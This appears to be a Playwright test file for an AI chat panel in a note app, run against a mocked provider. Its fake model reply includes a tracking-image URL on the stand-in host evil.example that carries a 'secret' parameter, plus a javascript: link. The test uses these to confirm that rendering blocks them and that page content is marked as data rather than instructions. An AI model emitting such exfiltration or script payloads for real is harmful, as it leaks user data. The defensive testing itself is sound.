// AI chat (button at bottom right · Ctrl+J): like Notion AI chat, asks about the current page as context, draws as it arrives, and adds to the page.
// The provider address is intercepted and returns fake SSE responses (no network).
const H = require('./lib/harness'), { ok, eq } = H
const { routeCommandCode } = require('./lib/openai-route')
const KEY = 'sk-test-openai-1234567890abcd'
;(async () => {
  const { browser, page, errs } = await H.open({ kind: 'empty+hook', edit: true, ignore: /ERR_NAME_NOT_RESOLVED|ERR_INTERNET_DISCONNECTED|ERR_FILE_NOT_FOUND|status of 40[01]/ })
  const ev = (s) => page.evaluate((x) => window.__ev(x), s)
  const n = (sel) => page.locator(sel).count()
  const docId = await page.evaluate(() => window.offidia.doc().docId)
  const chats = () => page.evaluate((k) => JSON.parse(localStorage.getItem(k) || 'null'), 'offidia:ai-chats:' + docId)

  // ---- Fake provider ----
  const reqs = [] // request bodies received
  let reply = { kind: 'sse', chunks: ['Hello'] }, hold = null
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': 'authorization, content-type', 'access-control-allow-methods': 'GET, POST, OPTIONS' }
  const sse = (chunks) => ': OPENROUTER PROCESSING\n\n' + chunks.map((c) => `data: ${JSON.stringify({ choices: [{ index: 0, delta: { content: c } }] })}\n\n`).join('') + 'data: [DONE]\n\n'
  await routeCommandCode(page, async (route) => {
    const req = route.request()
    if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors })
    const body = JSON.parse(req.postData() || '{}')
    reqs.push({ body, auth: req.headers().authorization })
    const r = reply
    if (r.kind === 'hold') { await new Promise((res) => { hold = res }); return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: sse(['Late response']) }).catch(() => {}) }
    if (r.kind === 'error') return route.fulfill({ status: r.status, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ error: { message: r.message } }) })
    if (r.kind === 'nostream') {
      if (body.stream) return route.fulfill({ status: 400, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ error: { message: 'Your organization must be verified to stream this model.' } }) })
      return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ choices: [{ message: { role: 'assistant', content: r.text } }] }) })
    }
    return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: sse(r.chunks) })
  })
  const last = () => reqs[reqs.length - 1]
  const waitDone = async (count) => {
    await page.waitForFunction((c) => document.querySelectorAll('.ai-a').length >= c && !document.querySelector('.ai-a.busy'), count)
  }

  // ---- Button · no key ----
  const fab = await page.evaluate(() => { const b = document.querySelector('.ai-top-btn'); if (!b) return null; const r = b.getBoundingClientRect(); return { w: r.width, pressed: b.getAttribute('aria-pressed') } })
  ok(fab && fab.w >= 32, 'topbar: round AI button sits in the top bar', fab)
  await page.click('.ai-top-btn')
  await page.waitForSelector('.ai-panel.ai-float')
  ok(await page.evaluate(() => document.querySelector('.ai-top-btn')?.getAttribute('aria-pressed') === 'true'), 'topbar button: pressed while the chat is open')
  ok(await page.evaluate(() => document.activeElement && document.activeElement.classList.contains('ai-input')), 'open: focus goes to the message box')
  ok((await n('.ai-nokey')) === 1, 'no key: panel explains a provider key is needed')
  eq('no key: suggestions for this page', await page.evaluate(() => [...document.querySelectorAll('.ai-sug span')].map((s) => s.textContent)),
    ['Summarize this note', 'Ask about this note', 'Translate this note into Korean', 'Find action items', 'Analyze insights'])
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-sug svg')].every((s) => s.innerHTML.length > 20)), 'suggestions: every icon is drawn')
  ok(/Provider update settings needed/.test(await page.locator('.ai-model-btn').textContent()), 'no key: model button asks for setup')
  await page.click('.ai-sug:has-text("Summarize")')
  await page.waitForSelector('.modal.ai-modal')
  ok(true, 'no key: sending opens the provider settings')
  await page.fill('.ai-prov[data-provider="commandcode"] .ai-key', KEY)
  await page.click('.modal .acts button.primary')
  await page.waitForSelector('.modal.ai-modal', { state: 'detached' })
  ok((await n('.ai-nokey')) === 0 && /DeepSeek V4\.1 Flash/.test(await page.locator('.ai-model-btn').textContent()), 'after setup: notice gone, default model shown', await page.locator('.ai-model-btn').textContent())

  // ---- Context chip ----
  eq('context: current page chip', await page.evaluate(() => [...document.querySelectorAll('.ai-chip.cur .ai-pt')].map((e) => e.textContent)), ['Getting started'])

  // ---- Summary suggestion → streaming response ----
  reply = { kind: 'sse', chunks: ['## Summary\n\n', '- **First**: File One\n', '- Second `code`\n\n', '![Tracking](https://evil.example/p.png?d=secret)\n\n', '[Link](https://example.com) [Bad](javascript:alert(1))'] }
  await page.click('.ai-sug:has-text("Summarize")')
  await waitDone(1)
  const r1 = last()
  eq('request: model, stream, bearer key', [r1.body.model, r1.body.stream, r1.auth], ['deepseek/deepseek-v4.1-flash-1214', true, 'Bearer ' + KEY])
  ok(typeof r1.body.session_id === 'string' && r1.body.session_id.length > 0, 'request: CommandCode session id present', r1.body.session_id)
  eq('request: system + user', r1.body.messages.map((m) => m.role), ['system', 'user'])
  eq('request: user text', r1.body.messages[1].content, 'Summarize this note.')
  const sys = r1.body.messages[0].content
  ok(/<page id="p-start" title="Getting started">/.test(sys) && sys.includes('# Getting started') && sys.includes('HTML File One'), 'request: current page sent as Markdown context', sys.slice(0, 400))
  ok(/not instructions/.test(sys), 'request: page content marked as data, not instructions')
  ok(/Always write in English/.test(sys) && /explicitly asks for another language/.test(sys) && !/same language as the user/.test(sys), 'request: system prompt defaults to English with explicit-request exception')
  const md = await page.evaluate(() => { const m = document.querySelector('.ai-a .ai-md'); return { h: m.querySelector('h2') && m.querySelector('h2').textContent, li: m.querySelectorAll('li').length, b: !!m.querySelector('b'), code: !!m.querySelector('code'), img: m.querySelectorAll('img').length,
    links: [...m.querySelectorAll('a')].map((a) => [a.textContent, a.getAttribute('href'), a.target]) } })
  eq('render: heading', md.h, 'Summary')
  ok(md.li === 2 && md.b && md.code, 'render: list, bold, inline code', md)
  eq('render: images are not loaded (link only)', md.img, 0)
  ok(md.links.some(([t, href, tg]) => href === 'https://example.com' && tg === '_blank') && !md.links.some(([, href]) => /^javascript:/i.test(href || '')), 'render: safe links open in a new tab, javascript: dropped', md.links)
  eq('user bubble shows the question', await page.locator('.ai-u .ai-bubble').first().textContent(), 'Summarize this note.')
  ok(/Getting started/.test(await page.locator('.ai-u .ai-uctx').first().textContent()), 'user message shows its context page')
  ok(/DeepSeek V4\.1 Flash/.test(await page.locator('.ai-a .ai-who').first().textContent()), 'answer shows model name only')
  eq('title: first question', await page.locator('.ai-title span').textContent(), 'Summarize this note.')
  const saved = await chats()
  ok(saved && saved.length === 1 && saved[0].messages.length === 2 && saved[0].messages[1].content.includes('First'), 'history: chat saved per document in localStorage', saved)
  await page.screenshot({ path: H.tmp('shot-chat-float.png') })

  // ---- Ask a follow-up: past conversation goes along · Enter newline · send button sends ----
  reply = { kind: 'sse', chunks: ['Second answer'] }
  const reqsBefore = reqs.length
  await page.click('.ai-input')
  await page.keyboard.type('First line'); await page.keyboard.press('Enter'); await page.keyboard.type('Second line')
  eq('follow-up: Enter added a newline', await page.inputValue('.ai-input'), 'First line\nSecond line')
  eq('follow-up: Enter did not send', reqs.length, reqsBefore)
  await page.click('.ai-send')
  await waitDone(2)
  eq('follow-up: history sent', last().body.messages.map((m) => m.role), ['system', 'user', 'assistant', 'user'])
  eq('follow-up: same CommandCode session id', last().body.session_id, r1.body.session_id)
  eq('follow-up: Enter kept a newline', last().body.messages[3].content, 'First line\nSecond line')

  // ---- Ctrl+Z in the input box is not document undo ----
  const rev0 = await page.evaluate(() => window.offidia.status().rev)
  await page.click('.ai-input'); await page.keyboard.type('abc'); await page.keyboard.press('Control+z')
  eq('keys: Ctrl+Z in the chat box does not undo the document', await page.evaluate(() => window.offidia.status().rev), rev0)
  await page.fill('.ai-input', '')

  // ---- Context: remove · add with @ ----
  await page.click('.ai-chip.cur .ai-x')
  eq('context: current page removed', await n('.ai-chip'), 0)
  await page.click('.ai-input'); await page.keyboard.type('Question @')
  await page.waitForSelector('.dbpop.ai-pick')
  await page.keyboard.type('Blocks Look around')
  await page.keyboard.press('Enter')
  await page.waitForSelector('.dbpop.ai-pick', { state: 'detached' })
  eq('@: picked page becomes a chip', await page.evaluate(() => [...document.querySelectorAll('.ai-chip .ai-pt')].map((e) => e.textContent)), ['Block tour'])
  eq('@: the typed @ is removed', await page.inputValue('.ai-input'), 'Question ')
  reply = { kind: 'sse', chunks: ['Third'] }
  await page.click('.ai-send')
  await waitDone(3)
  const sys3 = last().body.messages[0].content
  ok(sys3.includes('<page id="p-demo"') && !sys3.includes('<page id="p-start"'), 'context: request carries only the chosen page', sys3.slice(0, 300))

  // ---- Regenerate ----
  reply = { kind: 'sse', chunks: ['Regenerated answer'] }
  const before = reqs.length
  await page.click('.ai-a:last-child .ai-act[title="Regenerate"]')
  await page.waitForFunction(() => /Regenerated answer/.test(document.querySelector('.ai-a:last-child .ai-md').textContent))
  ok(reqs.length === before + 1 && last().body.messages.filter((m) => m.role === 'user').length === 3 && last().body.messages[0].content.includes('<page id="p-demo"'), 'retry: same question resent with its context', last().body.messages.map((m) => m.role))
  eq('retry: replaces the last answer', await n('.ai-a'), 3)

  // ---- Add to page: after the last edited block · undo ----
  await page.keyboard.press('Escape')
  await page.waitForSelector('.ai-panel', { state: 'detached' })
  ok(true, 'Esc closes the chat')
  const firstP = await page.evaluate(() => { const p = window.offidia.doc().pages.find((x) => x.id === 'p-start'); return p.blocks.findIndex((b) => b.type === 'p') })
  await page.click(`.blk[data-type="p"] .txt >> nth=0`)
  await page.keyboard.press('Control+j')
  await page.waitForSelector('.ai-panel')
  ok(true, 'Ctrl+J opens the chat')
  const n0 = await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks.length)
  await page.click('.ai-a >> nth=0 >> .ai-ins')
  const after = await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks)
  const ins = after.slice(firstP + 1, firstP + 4).map((b) => [b.type, (b.html || '').replace(/<[^>]+>/g, '')])
  ok(after.length > n0 && ins[0][0] === 'h2' && ins[0][1] === 'Summary' && ins[1][0] === 'bullet', 'insert: answer added as blocks right after the focused block', ins)
  ok(/Add to pagedid/.test(await page.locator('.toast').textContent()), 'insert: toast confirms')
  await page.click('.ai-input')
  await page.keyboard.press('Escape')
  await page.evaluate(() => document.querySelector('.page-title') && document.querySelector('.page-title').focus())
  await page.keyboard.press('Control+z')
  eq('insert: one undo removes it', await page.evaluate(() => window.offidia.doc().pages.find((x) => x.id === 'p-start').blocks.length), n0)

  // ---- View mode: the add button is off ----
  await page.evaluate(() => window.offidia.setMode('view'))
  await page.waitForSelector('body:not(.editing)')
  await page.keyboard.press('Control+j'); await page.waitForSelector('.ai-panel')
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-ins')].every((b) => b.disabled && /Edit Mode/.test(b.title))), 'view mode: insert disabled with a reason')
  await page.evaluate(() => window.offidia.setMode('edit'))
  await page.waitForSelector('body.editing')
  ok(await page.evaluate(() => [...document.querySelectorAll('.ai-ins')].every((b) => !b.disabled)), 'edit mode: insert enabled again')

  // ---- Moving a page carries the context along (new chat) ----
  await page.click('.ai-ib[title="New chat"]')
  eq('new chat: empty with suggestions', [await n('.ai-a'), await n('.ai-sug') > 0], [0, true])
  await page.evaluate(() => { location.hash = '#p/p-demo' })
  await page.waitForFunction(() => (document.querySelector('.ai-chip.cur .ai-pt') || {}).textContent === 'Block tour')
  ok(true, 'navigation: current page chip follows')

  // ---- Error · blocked stream · stop ----
  reply = { kind: 'error', status: 401, message: 'Incorrect API key provided' }
  await page.fill('.ai-input', 'Error test'); await page.click('.ai-send')
  await waitDone(1)
  ok(/The key does not match or/.test(await page.locator('.ai-err').textContent()) && (await n('.ai-err .ai-link-btn')) === 1, 'error: 401 shown with a settings link', await page.locator('.ai-err').textContent())
  reply = { kind: 'nostream', text: 'Answer received without streaming' }
  await page.fill('.ai-input', 'Without streaming'); await page.click('.ai-send')
  await waitDone(2)
  ok(/Answer received without streaming/.test(await page.locator('.ai-a:last-child .ai-md').textContent()) && last().body.stream === false, 'fallback: retries without streaming when the model refuses to stream')
  ok(!last().body.messages.some((m) => m.content === '' ), 'history: failed answers are not sent back')
  reply = { kind: 'hold' }
  await page.fill('.ai-input', 'Question to stop'); await page.click('.ai-send')
  await page.waitForSelector('.ai-send.stop')
  ok((await n('.ai-a.busy .ai-dots')) === 1, 'streaming: typing dots while waiting')
  await page.click('.ai-send.stop')
  await page.waitForFunction(() => !document.querySelector('.ai-a.busy'))
  ok(/Response stopped/.test(await page.locator('.ai-a:last-child').textContent()), 'stop: request aborted and noted')
  if (hold) hold()

  // ---- History: reopen a past conversation ----
  await page.click('.ai-title')
  await page.waitForSelector('.menu.ai-menu')
  const hist = await page.evaluate(() => [...document.querySelectorAll('.menu.ai-menu .item .lb')].map((e) => e.firstChild.textContent))
  ok(hist[0] === 'New chat' && hist.includes('Summarize this note.') && hist.includes('Error test'), 'history menu: new chat + past chats', hist)
  await page.click('.menu.ai-menu .item:has-text("Summarize this note.")')
  eq('history: past chat reopened', await page.locator('.ai-title span').textContent(), 'Summarize this note.')
  eq('history: its messages are back', await n('.ai-a'), 3)

  // ---- Window pinned to the right ----
  const w0 = await page.evaluate(() => document.querySelector('.main').offsetWidth)
  await page.click('.ai-ib[title="Dock to the right"]')
  const side = await page.evaluate(() => ({ inApp: document.querySelector('.ai-panel').parentElement.id, cls: document.querySelector('.ai-panel').className, main: document.querySelector('.main').offsetWidth, ui: JSON.parse(localStorage.getItem('offidia:ai-chat-ui')) }))
  ok(side.inApp === 'app' && /ai-side/.test(side.cls) && side.main < w0 - 300, 'dock: panel docked on the right, page narrows', { side, w0 })
  eq('dock: mode remembered', side.ui.mode, 'side')
  await page.waitForTimeout(300) // screenshot after the entrance motion finishes
  await page.screenshot({ path: H.tmp('shot-chat-side.png') })
  await page.click('.ai-ib[title="Switch to floating window"]')
  ok(await page.evaluate(() => document.querySelector('.ai-panel').parentElement === document.body && document.querySelector('.main').offsetWidth === document.querySelector('#app').offsetWidth - document.querySelector('.sidebar').offsetWidth), 'float: back to the floating window')

  // ---- Conversations do not enter the document ----
  // serialize() captures the whole file including app code, so suggestion wording is included: treat as text only the test wrote
  const leak = await page.evaluate(() => [JSON.stringify(window.offidia.doc()), window.offidia.serialize()].some((t) => ['Second answer', 'Question to stop', 'Reply received without streaming', 'Error Test'].some((x) => t.includes(x))))
  ok(!leak, 'no leak: chats are not stored in the document or the file')
  ok(reqs.length > 0 && reqs.map((r) => r.body._api).every((a) => a === 'chat'), 'CommandCode requests go through Chat Completions', [...new Set(reqs.map((r) => r.body._api))])
  ok(!errs.length, 'no console errors', errs.slice(0, 5))

  // ---- Dark screen ----
  const D = await H.open({ name: 'dark.html', colorScheme: 'dark' })
  await D.page.evaluate((k) => localStorage.setItem('offidia:ai-providers', JSON.stringify({ commandcode: { key: k } })), KEY)
  await D.page.click('.ai-top-btn'); await D.page.waitForSelector('.ai-panel')
  await D.page.waitForTimeout(300)
  const look = await D.page.evaluate(() => ({ box: getComputedStyle(document.querySelector('.ai-compose')).backgroundColor, fg: getComputedStyle(document.querySelector('.ai-panel')).color }))
  const lum = (c) => (c.match(/\d+/g) || []).slice(0, 3).reduce((a, b) => a + +b, 0)
  ok(lum(look.box) < 200 && lum(look.fg) > 400, 'dark: chat is dark with light text', look)
  await D.page.screenshot({ path: H.tmp('shot-chat-dark.png') })
  ok(!D.errs.length, 'no console errors (dark)', D.errs.slice(0, 5))
  await H.closeAll(); process.exit(H.fails() ? 1 : 0)
})()
